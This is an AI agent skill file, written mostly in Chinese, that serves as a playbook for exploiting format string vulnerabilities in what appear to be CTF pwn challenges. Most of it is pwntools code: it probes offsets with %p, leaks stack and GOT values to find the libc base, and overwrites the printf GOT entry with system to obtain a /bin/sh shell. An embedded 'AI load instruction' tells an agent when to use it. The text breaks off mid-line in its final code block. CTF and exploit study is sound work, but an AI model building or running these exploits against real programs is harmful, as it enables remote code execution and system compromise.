---
name: pwn-format-string
description: >-
  Format string vulnerability playbook. Use when printf(input) or similar functions are called with user-controlled format string. Covers stack leak, arbitrary read/write, and GOT hijacking.
---

# SKILL: 格式化字符串漏洞 — printf(input) 利用

> **AI LOAD INSTRUCTION**: Use this skill when user input is passed directly as a format string to printf/sprintf/fprintf. Focus on determining the offset, leaking data, and writing to arbitrary addresses.

## 1. 漏洞确认与偏移确定

```python
# 发送 %p 探测
io.sendline(b'AAAA%p.%p.%p.%p.%p.%p.%p.%p')
# 输出: AAAA0x7ff...0x0...(nil)...0x41414141...
# 找到 0x41414141 的位置 → 偏移 = N

# 或用 fmtstr 模块自动确定
from pwn import *
# 自动偏移（pwntools fmtstr_payload）
```

## 2. 信息泄露

### 读栈上数据（flag 在栈上）

```python
# 假设偏移 = 7，flag 在栈上第 10-13 个位置
for i in range(10, 14):
    io.sendline(f'%{i}$p'.encode())
    # 接收并解码 hex → bytes
```

### 读任意地址

```python
# 读取 GOT 表（泄露 libc 函数真实地址）
addr = elf.got['puts']
# 方法1: %s 读地址内容（addr 需在栈上）
payload = p64(addr) + b'%7$s'
# 方法2: 用 fmtstr 模块
```

### 泄露 libc 基址

```python
# 泄露 __libc_start_main 返回地址（在栈上）
# 或泄露 GOT 表中已解析的函数地址
puts_real = u64(io.recv(6).ljust(8, b'\x00'))
libc_base = puts_real - libc.symbols['puts']
```

## 3. 任意写（%n）

### 改 GOT 表（Partial RELRO）

```python
# 将 printf 的 GOT 改为 system
# 方法1: 手动 %n 写入
target = elf.got['printf']
system_addr = libc_base + libc.symbols['system']

# 写入需要分多次（每次写 2 字节，用 %hn）
# 用 pwntools fmtstr_payload 自动构造
payload = fmtstr_payload(7, {target: system_addr})
io.sendline(payload)
# 之后输入 "/bin/sh" → printf("/bin/sh") → system("/bin/sh")
```

### 常用写入格式

| 格式 | 写入大小 | 用途 |
|------|---------|------|
| `%n` | 4 字节 | 写完整地址 |
| `%hn` | 2 字节 | 分两次写（推荐） |
| `%hhn` | 1 字节 | 分四次写（最精确） |

## 4. 64 位注意事项

64 位下地址含 `\x00`，会截断字符串：
```python
# 错误: payload = p64(addr) + b'%7$s'  (addr 中的 \x00 截断)
# 正确: payload = b'%7$s' + b'AAAA' + p64(addr)  (地址放后面)
# 或: 利用栈上的现有指针（如 rbp 链）
```

## 5. 工具链

```
binary_analysis (checksec, 看 RELRO) → pwn_exploit (connect)
→ pwn_exploit (send '%p.%p...') → pwn_exploit (recv 确定偏移)
→ pwn_exploit (send leak payload) → pwn_exploit (libc_search)
→ pwn_exploit (send fmtstr_payload) → pwn_exploit (interactive)
```

## 6. pwntools fmtstr 速查

```python
from pwn import *
# 自动构造任意写 payload
# offset: 格式化字符串偏移
# writes: {addr: value} 字典
payload = fmtstr_payload(offset, {target_addr: target